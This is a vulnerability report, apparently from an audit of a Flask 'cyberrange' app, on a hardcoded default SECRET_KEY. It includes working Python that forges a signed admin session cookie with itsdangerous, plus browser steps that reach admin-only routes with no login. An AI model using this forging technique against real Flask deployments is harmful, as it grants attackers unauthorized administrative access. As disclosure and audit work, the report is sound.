# CONFIG-01: Hardcoded default SECRET_KEY lets anyone forge an admin session

## Affected code
`app.py`, line 7:
```python
app.config["SECRET_KEY"] = os.environ.get("SECRET_KEY", "cyberrange-dev-secret-change-me")
```
If `SECRET_KEY` is not set in the environment, the app runs with this fixed value.
Flask signs the `session` cookie with this key but does not encrypt it, so anyone who
knows the key can read and rewrite the cookie's contents and re-sign it.

## Preconditions
- The app is running with the default configuration (no `SECRET_KEY` environment
  variable set), which is how it was received and how it runs out of the box.
- The attacker needs no account and no valid credentials.

## Steps to reproduce

1. Confirm the admin account's ID in the database:
   ```python
   import sqlite3
   conn = sqlite3.connect(r"instance\cyberrange.sqlite")
   print(conn.execute("SELECT id, username, role FROM users").fetchall())
   ```
   Result: `admin` has `id = 1`.

2. In a separate folder (outside the repo), forge a session cookie signed with the
   hardcoded default key:
   ```python
   from itsdangerous import URLSafeTimedSerializer
   import hashlib

   SECRET_KEY = "cyberrange-dev-secret-change-me"
   serializer = URLSafeTimedSerializer(
       SECRET_KEY,
       salt="cookie-session",
       signer_kwargs={"key_derivation": "hmac", "digest_method": hashlib.sha1},
   )
   print(serializer.dumps({"user_id": 1, "role": "admin"}))
   ```
   This prints a valid, correctly-signed cookie value.

3. Open the app in a browser with no login (incognito window), go to any page once so
   a `session` cookie exists, then open DevTools (F12) > Application > Cookies, and
   replace the `session` cookie's value with the value from step 2.

4. Reload the page and visit `/profile`: the page shows the admin account
   (`admin@cyberrange.local`, role `admin`) with no login performed.

5. Visit `/manage`: the Challenge Management page (an admin/author-only route, enforced
   by `role_required("admin", "author")`) loads with no login performed.

6. For comparison, open a brand-new incognito window (no cookie at all) and visit
   `/manage` directly: it redirects to `/login`, confirming that the forged cookie, not
   a real login, is what grants access in steps 4 and 5.

## Expected behavior
Without a valid login, every request should be redirected to `/login`, and no route
protected by `login_required` or `role_required` should be reachable.

## Actual behavior
A visitor with no account and no credentials reaches `/profile` and `/manage` as admin,
by forging a cookie signed with the hardcoded default `SECRET_KEY`.

## Evidence
- `before/01-profile-shows-admin-via-forged-cookie.png`
- `before/02-fresh-window-shows-login-not-logged-in.png`
- `before/03-manage-page-with-forged-session-cookie.png`
